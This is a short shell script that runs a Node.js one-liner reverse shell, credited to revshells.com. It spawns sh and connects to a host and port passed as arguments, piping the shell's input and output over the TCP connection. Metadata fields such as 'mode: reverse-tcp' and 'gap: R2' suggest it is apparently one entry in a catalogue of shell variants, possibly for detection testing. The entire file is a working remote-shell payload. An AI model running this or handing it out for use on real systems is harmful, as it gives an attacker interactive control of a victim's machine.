#!/bin/sh
# @file node-pipe.sh
# @brief Node starts sh on pipes and copies between them and the connection.
# @author Santiago Caicedo
#
# source: revshells.com, node.js #2
# mode: reverse-tcp
# needs: node
# expect: none
# gap: R2

exec node -e '(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("sh",[]);var client=new net.Socket();client.connect(Number(process.argv[2]),process.argv[1],function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});sh.on("exit",function(){process.exit(0);});return /a/;})();' "$1" "$2"
